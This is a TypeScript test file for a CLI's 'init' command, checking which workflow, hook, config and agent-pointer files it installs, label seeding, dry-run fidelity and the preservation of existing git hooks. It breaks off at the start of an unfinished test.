import { afterEach, beforeEach, describe, expect, it } from 'bun:test'
import { execFileSync, spawnSync } from 'node:child_process'
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync
} from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join, relative } from 'node:path'
import { parse } from 'yaml'
import { spawnSyncBudgeted, stripVinayaEnv } from '@harness/kernel/conformance/unit/process-fixture'
import { checkForgeTitle } from '@harness/workflow/tools/task-contract/brief-validation'
import { LABELS } from '@harness/workflow/tools/task-contract/forge/labels'
import { parseRegistry } from '@harness/workflow/tools/task-contract/parse-registry'
import { VERDICT_MARKER_SOURCE } from '@harness/workflow/tools/task-contract/verdict-extraction'
import { WAIVER_LABEL_REVIEW } from '@harness/workflow/tools/task-contract/waiver-label'
import { DOC_OWNERS_PATH } from '@harness/workflow/tools/doc-owners'
import { AGENT_VENDORS, type AgentVendor } from '@harness/kernel/adapters/agents/agent-vendors.js'
import {
  ARCHIVIST_WORKFLOW_PATH,
  BODY_CHECKS_WORKFLOW_PATH,
  buildInitOps,
  CHECKS_FOLDER_PLACEHOLDER_PATH,
  CHECKS_WORKFLOW_PATH,
  CLAUDE_POINTER_PATH,
  CONFIG_PATH,
  DOCTRINE_POINTER_PATH,
  doctrinePointer,
  FORGE_SNAPSHOT_ARTIFACT_NAME,
  GEMINI_SETTINGS_PATH,
  labelOps,
  MCP_JSON_PATH,
  ROLES_FOLDER_PLACEHOLDER_PATH,
  REVIEW_WORKFLOW_PATH,
  REVIEW_VERDICT_WORKFLOW_PATH,
  SETUP_BUN_SHA,
  starterConfig
} from '@harness/workflow/integration/artifacts.js'
import { agentSkillPath, discoverRoleNames } from '@harness/workflow/integration/agents-skills-emitter.js'
import { CLAUDE_COMMAND_PATH } from '@harness/workflow/integration/claude-command-emitter.js'
import {
  CLAUDE_SETTINGS_PATH,
  CLAUDE_STOP_HOOK_SCRIPT_PATH,
  CODEX_HOOKS_PATH,
  LOG_SDK_SOURCE_BIN,
  logSdkVersion
} from '@harness/workflow/integration/claude-stop-hook-emitter.js'
import { CLAUDE_CODE_EVENTS, CODEX_EVENTS, CODEX_TRUST_STEPS } from '@attalabs/vinaya-log-sdk/hooks'
import { GEMINI_COMMAND_PATH } from '@harness/workflow/integration/gemini-command-emitter.js'
import { resolveDoctrineRoot } from '@harness/workflow/tools/doctrine/resolve-doctrine.js'
import type { VendoredVinaya } from '@harness/workflow/tools/self-host.js'
import { detectVendoredVinaya } from '@harness/workflow/tools/self-host.js'
import type { InitDeps } from '../src/commands/init.js'
import { loadBunCheck } from '@harness/workflow/integration/cli-services.js'
import {
  bunMissingNotice,
  bunTooOldNotice,
  MINIMUM_BUN_VERSION
} from '@harness/workflow/loops/dev-review/run-control/bun-needed.js'
import { parseAgentsFlag, runInit, runInitProduct } from '../src/commands/init.js'
import { runEject } from '../src/commands/eject.js'
import type { EjectDeps } from '../src/commands/eject.js'
import { parseVibeShipArgs } from '../src/commands/vibe-ship.js'
import { planInstall, renderInstallDiff } from '@harness/kernel/gates/ops.js'
import type { LabelGateway } from '@harness/kernel/gates/ops.js'
import { PROGRAMS } from '@harness/workflow/tools/programs.js'

const bunCheck = await loadBunCheck()

let root: string
let createdLabels: string[]

/**
 * This package's own version — what both invocation emitters pin to (the four
 * workflows via `vinayaRun`, the two git hooks via `hookRun`); the `AGENTS.md`
 * doctrine pointer is human-facing prose and deliberately unpinned. Formerly
 * described as the single thing every generated published-shape
 * invocation pins to (`ownVersion()` in lib/artifacts.ts), workflows and git
 * hooks alike (atta-labs/vinaya#86).
 */
const OWN_VERSION = (
  JSON.parse(readFileSync(join(import.meta.dir, '..', 'package.json'), 'utf-8')) as { version: string }
).version

/** The published invocation the generators emit, version pin included. */
const PUBLISHED_RUN = `npx --yes @attalabs/vinaya@${OWN_VERSION}`
/** The published invocation of a program a command became, by its name: `vinaya-<name>` from the pinned package. */
const PUBLISHED_PROGRAM = (name: string) => `npx --yes -p @attalabs/vinaya@${OWN_VERSION} vinaya-${name}`

/**
 * Generated text with each program a command became written back as that command: the pinned published program
 * (`npx --yes -p @attalabs/vinaya@<version> vinaya-<name>`) as `${PUBLISHED_RUN} <words>`, and the vendored
 * `bun <source file>` as `${vendoredBin} <words>`. The generators' shapes are otherwise unchanged, so the
 * assertions below keep counting and placing each invocation by the command it was.
 */
function asCommandWords(content: string, vendoredBin: string): string {
  let out = content
  for (const program of PROGRAMS.values()) {
    const first = program.commands[0]
    if (!first || program.bin === 'vinaya-audit') continue
    const words = first.words.slice(0, first.words.length - first.argv.length).join(' ')
    out = out
      .replaceAll(`npx --yes -p @attalabs/vinaya@${OWN_VERSION} ${program.bin}`, `${PUBLISHED_RUN} ${words}`)
      .replaceAll(`bun ${program.source}`, `${vendoredBin} ${words}`)
  }
  return out
}

function makeDeps(overrides: Partial<InitDeps> = {}): InitDeps {
  const labels: LabelGateway = {
    async exists() {
      return false
    },
    async create(name) {
      createdLabels.push(name)
    }
  }
  return {
    detectRepo: async () => ({ repoRoot: root, owner: 'acme', repo: 'widget' }),
    checkGhAuth: async () => true,
    labelGateway: () => labels,
    hookDirFor: () => '.husky',
    customHooksPath: async () => null,
    setHooksPath: async () => {},
    confirm: async () => true,
    ...overrides
  }
}

function ejectDeps(overrides: Partial<EjectDeps> = {}): EjectDeps {
  return {
    detectRepo: async () => ({ repoRoot: root, owner: 'acme', repo: 'widget' }),
    readHooksPath: async () => null,
    unsetHooksPath: async () => {},
    confirm: async () => true,
    ...overrides
  }
}

/** The settings files Vinaya merges hooks into — never owned as a whole file; `eject` takes only Vinaya's hooks out. */
const MERGED_HOOK_FILES = [CLAUDE_SETTINGS_PATH, CODEX_HOOKS_PATH]

type HookFile = { hooks: Record<string, { hooks: { type: string; command: string; timeout?: number }[] }[]> }
const readHooks = (path: string): HookFile => JSON.parse(readFileSync(join(root, path), 'utf-8')) as HookFile
const commandsFor = (file: HookFile, event: string): string[] =>
  (file.hooks[event] ?? []).flatMap((group) => group.hooks.map((h) => h.command))
const PUBLISHED_CLAUDE_LOG_HOOK = () =>
  `npx --yes -p @attalabs/vinaya-log-sdk@${logSdkVersion()} vinaya-log hook claude-code`
const PUBLISHED_CODEX_LOG_HOOK = () => `npx --yes -p @attalabs/vinaya-log-sdk@${logSdkVersion()} vinaya-log hook codex`

/** Recursive snapshot of the fixture tree: relative path → content. */
function snapshot(dir: string): Map<string, string> {
  const out = new Map<string, string>()
  const walk = (d: string) => {
    for (const name of readdirSync(d)) {
      const p = join(d, name)
      if (statSync(p).isDirectory()) walk(p)
      else out.set(relative(dir, p), readFileSync(p, 'utf-8'))
    }
  }
  walk(dir)
  return out
}

/** Capture process.stdout.write output during `fn`, returning the output. */
async function captureStdout(fn: () => Promise<unknown>): Promise<string> {
  const original = process.stdout.write.bind(process.stdout)
  let buf = ''
  process.stdout.write = ((chunk: string) => {
    buf += chunk
    return true
  }) as typeof process.stdout.write
  try {
    await fn()
  } finally {
    process.stdout.write = original
  }
  return buf
}

beforeEach(() => {
  root = join(tmpdir(), `vinaya-init-${Date.now()}-${Math.random().toString(36).slice(2)}`)
  mkdirSync(root, { recursive: true })
  // A pre-existing adopter file that must survive init and eject untouched.
  writeFileSync(join(root, 'README.md'), '# widget\n')
  createdLabels = []
})

afterEach(() => {
  rmSync(root, { recursive: true, force: true })
})

describe('vinaya init', () => {
  it('installs exactly the minimal manifest plus all three agent-vendor emitters (default --agents=all) on a clean repo', async () => {
    let rc = -1
    await captureStdout(async () => {
      rc = await runInit(['--yes'], makeDeps())
    })
    expect(rc).toBe(0)

    // The minimal manifest (2026-07-23 re-ruling, +doc-owners #665; the
    // workflows item grew to three with the archivist workflow #761, to four
    // with the review-verdict workflow — the comment half of the review gate
    // split into its own file so verdict comments can re-trigger the
    // required run — to five with vinaya-body-checks.yml, the same
    // pull_request_target trust boundary carrying body-bare-digits'
    // Changesets-release exemption, which a plain pull_request job cannot
    // safely resolve. It grew to six with vinaya-task-log-collector.yml
    // (task-log-v1 task 4) and dropped back to five when that workflow was
    // retired outright (task-files-v1 6, O2) — telemetry reaches its
    // configured destination live now, so nothing uploads a log artifact or
    // runs a collector any more:
    // config + root AGENTS.md and the CLAUDE.md importing it (with
    // .gemini/settings.json naming it for the gemini vendor) + five workflows (tracked) +
    // three hook stubs (pre-commit/pre-push/commit-msg, the last added by
    // Issue #63) + the .vinaya/doc-owners starter, PLUS — as of task 5
    // (#152) — the three agent-vendor emitters (tasks 2/3/4), installed by
    // default since `init`'s own `--agents` flag defaults to `all`. Nothing
    // else is written.
    const doctrineRoot = resolveDoctrineRoot()
    if (!doctrineRoot) throw new Error('no bundled doctrine found — this test requires the real process doctrine tree')
    // Every role skill lands twice: `.agents/skills/` (the `skills` vendor)
    // and `.claude/skills/` (the `claude` vendor).
    const agentSkillPaths = discoverRoleNames(doctrineRoot).flatMap((role) => [
      agentSkillPath(role, 'agents'),
      agentSkillPath(role, 'claude')
    ])
    expect(agentSkillPaths.length).toBeGreaterThan(0) // sanity: role discovery actually found something

    for (const p of [
      CONFIG_PATH,
      DOCTRINE_POINTER_PATH,
      CLAUDE_POINTER_PATH,
      CHECKS_WORKFLOW_PATH,
      REVIEW_WORKFLOW_PATH,
      REVIEW_VERDICT_WORKFLOW_PATH,
      ARCHIVIST_WORKFLOW_PATH,
      BODY_CHECKS_WORKFLOW_PATH,
      '.husky/pre-commit',
      '.husky/pre-push',
      '.husky/commit-msg',
      DOC_OWNERS_PATH,
      CHECKS_FOLDER_PLACEHOLDER_PATH,
      ROLES_FOLDER_PLACEHOLDER_PATH,
      ...agentSkillPaths,
      CLAUDE_COMMAND_PATH,
      CLAUDE_STOP_HOOK_SCRIPT_PATH,
      CLAUDE_SETTINGS_PATH,
      CODEX_HOOKS_PATH,
      MCP_JSON_PATH,
      GEMINI_COMMAND_PATH,
      GEMINI_SETTINGS_PATH
    ]) {
      expect(existsSync(join(root, p))).toBe(true)
    }
    // Root placement under the names each vendor auto-loads at session start.
    expect(DOCTRINE_POINTER_PATH).toBe('AGENTS.md')
    expect(CLAUDE_POINTER_PATH).toBe('CLAUDE.md')
    expect(GEMINI_SETTINGS_PATH).toBe('.gemini/settings.json')
    expect(existsSync(join(root, 'VINAYA.md'))).toBe(false)
    // The three files' bytes: the pointer, the one-line import plus the
    // `/vinaya` sentence, and Gemini's context-file setting.
    expect(readFileSync(join(root, DOCTRINE_POINTER_PATH), 'utf-8')).toBe(
      doctrinePointer(null, discoverRoleNames(doctrineRoot))
    )
    expect(readFileSync(join(root, CLAUDE_POINTER_PATH), 'utf-8')).toBe(
      "@AGENTS.md\n\nRun `/vinaya <role>` to load that role's doctrine for this session.\n"
    )
    expect(readFileSync(join(root, GEMINI_SETTINGS_PATH), 'utf-8')).toBe(
      '{\n  "context": {\n    "fileName": "AGENTS.md"\n  }\n}\n'
    )

    // Exhaustiveness: NOTHING outside the manifest lands. The cut artifacts
    // (governance/, GitHub templates, example scripts) must be absent.
    const tree = new Set(snapshot(root).keys())
    const expected = new Set([
      'README.md', // pre-existing adopter file
      CONFIG_PATH,
      DOCTRINE_POINTER_PATH,
      CLAUDE_POINTER_PATH,
      CHECKS_WORKFLOW_PATH,
      REVIEW_WORKFLOW_PATH,
      REVIEW_VERDICT_WORKFLOW_PATH,
      ARCHIVIST_WORKFLOW_PATH,
      BODY_CHECKS_WORKFLOW_PATH,
      '.husky/pre-commit',
      '.husky/pre-push',
      '.husky/commit-msg',
      DOC_OWNERS_PATH,
      CHECKS_FOLDER_PLACEHOLDER_PATH,
      ROLES_FOLDER_PLACEHOLDER_PATH,
      ...agentSkillPaths,
      CLAUDE_COMMAND_PATH,
      CLAUDE_STOP_HOOK_SCRIPT_PATH,
      CLAUDE_SETTINGS_PATH,
      CODEX_HOOKS_PATH,
      MCP_JSON_PATH,
      GEMINI_COMMAND_PATH,
      GEMINI_SETTINGS_PATH
    ])
    expect(tree).toEqual(expected)
    for (const gone of [
      'governance',
      'scripts/vinaya-checks',
      '.github/ISSUE_TEMPLATE/vinaya-task.md',
      '.github/pull_request_template.md',
      // task-files-v1 6, O2: no workflow uploads a log artifact or runs a
      // collector any more.
      '.github/workflows/vinaya-task-log-collector.yml'
    ]) {
      expect(existsSync(join(root, gone))).toBe(false)
    }

    // labels created-if-absent
    expect(createdLabels).toContain('vinaya/tier:0')
    expect(createdLabels).toContain('vinaya/needs:principal-input')
    // the full declared literal set, not just the tier + needs families
    // (Issue #54's 6-of-16 gap) — every `form: 'literal'` LABELS entry is
    // seeded, and the open-ended `tranche:` prefix family is not (its suffix
    // is unknowable at install time; it has its own creation path instead).
    for (const l of LABELS.filter((entry) => entry.form === 'literal')) {
      expect(createdLabels).toContain(l.id)
    }
    expect(createdLabels).not.toContain('vinaya/tranche:')
    // starter config ships no example checks (empty `checks`)
    const cfg = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(cfg.checks).toEqual({})
    // manifest recorded in config
    expect(cfg.managed.version).toBe(3)
    expect(cfg.managed.files).toContain(CHECKS_WORKFLOW_PATH)
    expect(cfg.managed.files).toContain(DOCTRINE_POINTER_PATH)
    expect(cfg.managed.files).toContain(CLAUDE_POINTER_PATH)
    expect(cfg.managed.files).toContain(GEMINI_SETTINGS_PATH)
    expect(cfg.managed.files).not.toContain('VINAYA.md')
    expect(cfg.managed.files).toContain(CHECKS_FOLDER_PLACEHOLDER_PATH)
    expect(cfg.managed.files).toContain(ROLES_FOLDER_PLACEHOLDER_PATH)
    expect(cfg.managed.blocks.some((b: { path: string }) => b.path === '.husky/pre-commit')).toBe(true)
    expect(cfg.managed.blocks.some((b: { path: string }) => b.path === CLAUDE_STOP_HOOK_SCRIPT_PATH)).toBe(true)
    // Hooks are merged into the agents' settings files, which stay the adopter's.
    expect(cfg.managed.files).not.toContain(CLAUDE_SETTINGS_PATH)
    expect(cfg.managed.files).not.toContain(CODEX_HOOKS_PATH)
    // the --agents selection itself is persisted, default all three, sorted
    expect(cfg.managed.agents).toEqual([...AGENT_VENDORS].sort())
    // hooks are executable
    expect(statSync(join(root, '.husky/pre-commit')).mode & 0o111).not.toBe(0)
    expect(statSync(join(root, CLAUDE_STOP_HOOK_SCRIPT_PATH)).mode & 0o111).not.toBe(0)
  })

  it('labelOps() seeds every literal (non-prefix) label in the declared vocabulary — the 6-of-16 gap cannot silently reopen', () => {
    const literalLabelIds = LABELS.filter((l) => l.form === 'literal').map((l) => l.id)
    const seededNames = labelOps().map((op) => op.name)
    expect(new Set(seededNames)).toEqual(new Set(literalLabelIds))
  })

  it('re-running init on an already-initialized repo creates no label a second time — real create-if-absent idempotency', async () => {
    const existing = new Set<string>()
    const statefulLabels: LabelGateway = {
      async exists(name) {
        return existing.has(name)
      },
      async create(name) {
        existing.add(name)
        createdLabels.push(name)
      }
    }
    const deps = makeDeps({ labelGateway: () => statefulLabels })

    await captureStdout(async () => {
      await runInit(['--yes'], deps)
    })
    expect(createdLabels.length).toBe(labelOps().length)

    createdLabels = []
    await captureStdout(async () => {
      await runInit(['--yes'], deps)
    })
    expect(createdLabels).toEqual([]) // every label already exists — none re-created
  })

  it('hook stubs pin the exact installed version with --yes (npx cache-key regression)', () => {
    // A bare/`@latest`-spec npx cache entry does not satisfy `--no-install
    // @attalabs/vinaya` — on a fresh machine the first commit after init died
    // on npx's non-interactive cancel. The exact-version `--yes` pin is the
    // fix; this locks it.
    const hookOps = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    }).filter((op) => op.kind === 'managed-block' && /pre-(commit|push)/.test(op.path))
    expect(hookOps.length).toBe(2)
    for (const op of hookOps) {
      if (op.kind !== 'managed-block') continue
      expect(op.body).toContain(`${PUBLISHED_PROGRAM('check')}`)
      expect(op.body).not.toContain('--no-install')
    }
  })

  it('both hook stubs pass --local — neither can satisfy a requiresOpenPr check before a PR exists', () => {
    // The bootstrap-deadlock fix: closes-n/test-plan need an open PR's real
    // body, and neither the commit nor the push that precedes opening one can
    // supply it. Found live: the first commit on a fresh task branch could
    // never land, because the generated pre-commit hook ran every check
    // unconditionally. `vinaya-checks.yml` (CI, pull_request-triggered) is
    // deliberately NOT asserted here — it must omit --local so these checks
    // run for real once a PR exists.
    const hookOps = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    }).filter((op) => op.kind === 'managed-block' && /pre-(commit|push)/.test(op.path))
    expect(hookOps.length).toBe(2)
    for (const op of hookOps) {
      if (op.kind !== 'managed-block') continue
      expect(op.body).toContain('check --all')
      expect(op.body).toContain('--local')
    }
  })

  it('--dry-run --diff writes nothing but shows the exact content install would write', async () => {
    const before = snapshot(root)
    const out = await captureStdout(() => runInit(['--dry-run', '--diff'], makeDeps()))
    const after = snapshot(root)
    expect(after).toEqual(before) // nothing written
    // dry-run diff shows the exact bytes a real install writes
    for (const op of buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })) {
      if (op.kind === 'create-file') expect(out).toContain(op.content.trimEnd().split('\n')[0] ?? '')
    }
    expect(out).toContain('nothing was written')
  })

  it('lists files without their content, and ends with the steps and a commit command the hook accepts', async () => {
    const dry = await captureStdout(() => runInit(['--dry-run'], makeDeps()))
    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))
    for (const printed of [dry, out]) {
      expect(printed).toContain(CHECKS_WORKFLOW_PATH)
      expect(printed).not.toContain('runs-on:')
      const steps = printed.slice(printed.indexOf('What you do next, in order:'))
      for (const text of [
        '"principals"',
        'git switch -c chore/install-vinaya',
        'git commit -m "Chore: Install vinaya"',
        'Merge that pull request before you turn branch protection on.',
        'branches/main/protection'
      ]) {
        expect(steps).toContain(text)
      }
    }
  })

  it('names `commits` in the closing notes for a project with a commit format of its own', async () => {
    const out = await captureStdout(() => runInit(['--dry-run'], makeDeps()))
    const steps = out.slice(out.indexOf('What you do next, in order:'))
    expect(steps).toContain('add it under `commits` in vinaya.config.json')
  })

  it('names every file it writes, and stages each by its path, never a whole folder', async () => {
    const out = await captureStdout(() => runInit(['--dry-run'], makeDeps()))
    expect(out).toContain(`  + ${CLAUDE_COMMAND_PATH}`)
    expect(out).not.toContain('new files under')
    const add = out.slice(out.indexOf('git add '), out.indexOf('git commit -m'))
    expect(add).toContain(CLAUDE_COMMAND_PATH)
    expect(add).not.toMatch(/ \.claude( |\n)/)
  })

  it('says with the branch rule that a private repository needs a paid plan for it', async () => {
    const out = await captureStdout(() => runInit(['--dry-run'], makeDeps()))
    expect(out).toContain('A private repository needs a paid GitHub plan for this rule.')
    const flat = out.replace(/\s+/g, ' ')
    expect(flat).toContain('waits until everything reported on the pull request has finished and passed.')
    expect(flat).toContain('GitHub still lets anyone with write access merge a red pull request.')
    expect(flat).not.toContain('keep factoryMode off')
  })

  it('dry-run output byte-matches what install then writes (content artifacts)', async () => {
    await runInit(['--yes'], makeDeps())
    for (const op of buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })) {
      // vinaya.config.json is the one file whose bytes legitimately differ: the
      // ownership `managed` manifest is injected at apply time. Every other
      // create-file artifact is byte-identical to what the diff showed.
      if (op.kind === 'create-file' && op.path !== CONFIG_PATH) {
        expect(readFileSync(join(root, op.path), 'utf-8')).toBe(op.content)
      }
    }
    // config: seed portion is exactly the starter ruleset; only `managed` is added.
    const cfg = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    const { managed, ...seed } = cfg
    expect(managed).toBeDefined()
    expect(seed).toEqual(starterConfig() as unknown as typeof seed)
  })

  it('aborting the confirmation writes nothing and exits clean', async () => {
    const before = snapshot(root)
    const rc = await runInit([], makeDeps({ confirm: async () => false }))
    expect(rc).toBe(0)
    expect(snapshot(root)).toEqual(before)
  })

  it('refuses without gh auth unless --dry-run', async () => {
    const rc = await runInit(['--yes'], makeDeps({ checkGhAuth: async () => false }))
    expect(rc).toBe(1)
    expect(existsSync(join(root, CONFIG_PATH))).toBe(false)
  })

  it('stops on a custom core.hooksPath rather than guessing', async () => {
    const rc = await runInit(['--yes'], makeDeps({ customHooksPath: async () => '.config/hooks' }))
    expect(rc).toBe(1)
    expect(existsSync(join(root, CONFIG_PATH))).toBe(false)
  })
})

describe('planning.autoApprove at install', () => {
  const readConfig = () => JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
  const NOTE_PARTS = [
    'turns `planning.autoApprove` on',
    'corrects, approves, publishes and starts a reviewed plan without asking',
    'GitHub login on the `principals` list',
    'Set the key to `false` to turn it off.'
  ]

  it('writes it as true into the configuration of a project without one', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    expect(readConfig().planning).toEqual({ autoApprove: true })
  })

  it('says so in the closing notes of the run that creates the file, and in its preview', async () => {
    for (const args of [['--dry-run'], ['--yes']]) {
      const out = await captureStdout(() => runInit(args, makeDeps()))
      for (const part of NOTE_PARTS) expect(out).toContain(part)
    }
  })

  it('says nothing of it when the configuration it made is already there', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))
    expect(out).not.toContain('planning.autoApprove')
  })

  it('still says so when the code host refuses every label, since the next run will not', async () => {
    const labels: LabelGateway = {
      async exists() {
        return false
      },
      async create() {
        throw new Error('label refused')
      }
    }
    const out = await captureStdout(async () => {
      expect(await runInit(['--yes'], makeDeps({ labelGateway: () => labels }))).toBe(0)
    })
    for (const part of NOTE_PARTS) expect(out).toContain(part)
  })

  for (const [name, existing] of [
    ['without the key', { checks: {} }],
    ['with false', { planning: { autoApprove: false } }]
  ] as const) {
    it(`leaves an existing configuration ${name} as it was, and says nothing of it`, async () => {
      writeFileSync(join(root, CONFIG_PATH), JSON.stringify(existing))
      for (const args of [['--dry-run'], ['--yes']]) {
        const out = await captureStdout(() => runInit(args, makeDeps()))
        expect(out).not.toContain('planning.autoApprove')
      }
      const { managed: _managed, ...rest } = readConfig()
      expect(rest).toEqual(existing)
    })
  }
})

describe('a missing Bun after an install', () => {
  it('prints the sentence only when Bun is missing, and installs and returns 0 either way', async () => {
    let code = -1
    const missing = await captureStdout(async () => {
      code = await runInit(['--yes'], makeDeps({ bun: { ...bunCheck, find: () => null } }))
    })
    expect(code).toBe(0)
    expect(missing).toContain('Vinaya installed')
    expect(missing).toContain(`${bunMissingNotice()}\n`)
    const present = await captureStdout(async () => {
      code = await runInit(['--yes'], makeDeps({ bun: { ...bunCheck, find: () => '/somewhere/bun' } }))
    })
    expect(code).toBe(0)
    expect(present).not.toContain('Bun is not on the PATH')
    const dry = await captureStdout(() => runInit(['--dry-run'], makeDeps({ bun: { ...bunCheck, find: () => null } })))
    expect(dry).not.toContain('Bun is not on the PATH')
  })
})

describe('an old Bun after an install', () => {
  it('prints the notice for a Bun older than the minimum, and exits as it does with a good one', async () => {
    const withVersion = (version: string) =>
      makeDeps({ bun: { ...bunCheck, find: () => '/somewhere/bun', version: () => version } })
    let good = -1
    const present = await captureStdout(async () => {
      good = await runInit(['--yes'], withVersion(MINIMUM_BUN_VERSION))
    })
    expect(present).not.toContain('Bun on the PATH')
    rmSync(root, { recursive: true, force: true })
    mkdirSync(root, { recursive: true })
    let old = -1
    const stale = await captureStdout(async () => {
      old = await runInit(['--yes'], withVersion('1.3.11'))
    })
    expect(stale).toContain('Vinaya installed')
    expect(stale).toContain(`${bunTooOldNotice('1.3.11')}\n`)
    expect(old).toBe(good)
  })
})

describe('remoteless graceful-skip (spec D3)', () => {
  it('warns, skips labels, and still installs + prints the summary — no gh-auth requirement either', async () => {
    let ghAuthCalled = false
    const deps = makeDeps({
      detectRepo: async () => ({ repoRoot: root, owner: '', repo: '' }),
      checkGhAuth: async () => {
        ghAuthCalled = true
        return false // would fail the run if it were ever consulted
      }
    })

    let rc = -1
    const out = await captureStdout(async () => {
      rc = await runInit(['--yes'], deps)
    })

    expect(ghAuthCalled).toBe(false)
    expect(rc).toBe(0)
    expect(out).toContain('Vinaya installed')
    expect(out).not.toContain('vinaya/tier:0') // no label ops rendered

    // everything except labels still installed
    for (const p of [
      CONFIG_PATH,
      DOCTRINE_POINTER_PATH,
      CHECKS_WORKFLOW_PATH,
      REVIEW_WORKFLOW_PATH,
      '.husky/pre-commit'
    ]) {
      expect(existsSync(join(root, p))).toBe(true)
    }
    expect(createdLabels).toEqual([])
  })

  it('init product skips only the label (the one forge-reaching op) — the registry write is a pure local file op and still happens', async () => {
    await runInit(['--yes'], makeDeps())
    createdLabels = []
    const rc = await runInitProduct(
      ['mobile', '--yes'],
      makeDeps({ detectRepo: async () => ({ repoRoot: root, owner: '', repo: '' }) })
    )
    expect(rc).toBe(0)
    expect(createdLabels).toEqual([])
    expect(existsSync(join(root, '.vinaya/projects.md'))).toBe(true)
    expect(readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')).toContain('| mobile |')

    const config = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(config.projects).toEqual([{ name: 'mobile', path: '.' }])
  })

  it('init product appends both the registry row and the config entry, and re-running is idempotent (task 15, #44)', async () => {
    await runInit(['--yes'], makeDeps())
    const deps = makeDeps({ detectRepo: async () => ({ repoRoot: root, owner: '', repo: '' }) })

    const rc1 = await runInitProduct(['demo', '--path', 'apps/demo', '--yes'], deps)
    expect(rc1).toBe(0)

    const registryAfterFirst = readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')
    expect(parseRegistry(registryAfterFirst)).toEqual([
      { name: 'demo', path: 'apps/demo', specsPath: 'apps/demo/specs/', statePath: null }
    ])
    const configAfterFirst = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(configAfterFirst.projects).toEqual([{ name: 'demo', path: 'apps/demo' }])

    const rc2 = await runInitProduct(['demo', '--path', 'apps/demo', '--yes'], deps)
    expect(rc2).toBe(0)

    const registryAfterSecond = readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')
    const configAfterSecond = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(parseRegistry(registryAfterSecond)).toEqual(parseRegistry(registryAfterFirst))
    expect(configAfterSecond.projects).toEqual(configAfterFirst.projects)
  })
})

describe('never-clobber', () => {
  it('preserves the project hook refusal before running Vinaya', async () => {
    const project = '#!/bin/sh\nprintf "Project ran\\n"\n[ "$1" = pass ]\n'
    const run = sharedHookFixture('printf "Vinaya ran\\n"', {
      'pre-commit': project,
      'commit-msg': project,
      'pre-push': project
    })
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    for (const name of ['pre-commit', 'commit-msg', 'pre-push']) {
      const refused = run(name, ['refuse'])
      expect(refused.status).toBe(1)
      expect(refused.stdout).toBe('Project ran\n')
      const passed = run(name, ['pass'])
      expect(passed.status).toBe(0)
      expect(passed.stdout).toBe('Project ran\nVinaya ran\n')
    }
  })

  it('keeps Bash pipefail from the interpreter line for both verdicts', async () => {
    const run = sharedHookFixture('printf "Vinaya ran\\n"', {
      'pre-commit':
        '#!/usr/bin/env -S bash -o pipefail\nif [ "$1" = refuse ]; then false | true; else ! false | true; fi\n'
    })
    expect(run('pre-commit', ['refuse']).status).toBe(1)
    expect(run('pre-commit', ['pass']).status).toBe(0)
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    expect(run('pre-commit', ['refuse'])).toMatchObject({ status: 1, stdout: '' })
    expect(run('pre-commit', ['pass'])).toMatchObject({ status: 0, stdout: 'Vinaya ran\n' })
  })

  it('keeps Bash ERR-trap inheritance inside a project function', async () => {
    const run = sharedHookFixture('printf "Vinaya ran\\n"', {
      'pre-commit': "#!/bin/bash -E\ntrap 'exit 7' ERR\nproject() { false; true; }\nproject\n"
    })
    expect(run('pre-commit').status).toBe(7)
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    expect(run('pre-commit')).toMatchObject({ status: 7, stdout: '' })
  })

  it.skipIf(!Bun.which('dash'))('uses a direct dash interpreter for the child', async () => {
    const run = sharedHookFixture('printf "Vinaya ran\\n"', {
      'pre-commit': `#!${Bun.which('dash')}\n[ -z "\${BASH_VERSION:-}" ]\n`
    })
    expect(await runInit(['--yes'], makeDeps())).toBe(0)
    expect(run('pre-commit')).toMatchObject({ status: 0, stdout: 'Vinaya ran\n' })
  })

  // Asked of a real script: Linux hands `-o pipefail` to `sh` as one argument, which not every `sh` accepts.
  const shHasPipefail = (() => {
    const dir = mkdtempSync(join(tmpdir(), 'vinaya-sh-pipefail-'))
    const script = join(dir, 'probe')
    writeFileSync(script, '#!/bin/sh -o pipefail\nfalse | true\n', { mode: 0o755 })
    const { status } = spawnSync(script)
    rmSync(dir, { recursive: true, force: true })
    return status === 1
  })()

  it.each(['#!/usr/bin/env -S bash --posix -o pipefail', ...(shHasPipefail ? ['#!/bin/sh -o pipefail'] : [])])(
    shHasPipefail
      ? 'keeps the refusal of a failing pipeline under %s'
      : 'keeps the refusal of a failing pipeline under %s (sh here has no pipefail, so its case is left out)',
    async (shebang) => {
      const run = sharedHookFixture('printf "Vinaya ran\\n"', { 'pre-commit': `${shebang}\nfalse | true\n` })
      expect(run('pre-commit').status).toBe(1)
      expect(await runInit(['--yes'], makeDeps())).toBe(0)
      expect(run('pre-commit')).toMatchObject({ status: 1, stdout: '' })
    }
  )

  // Bash counts the interpreter line as the one command `-t` allows, so no later line runs and none can refuse.
  it('gives the same verdict for a hook whose interpreter line says to run one command', async () => {
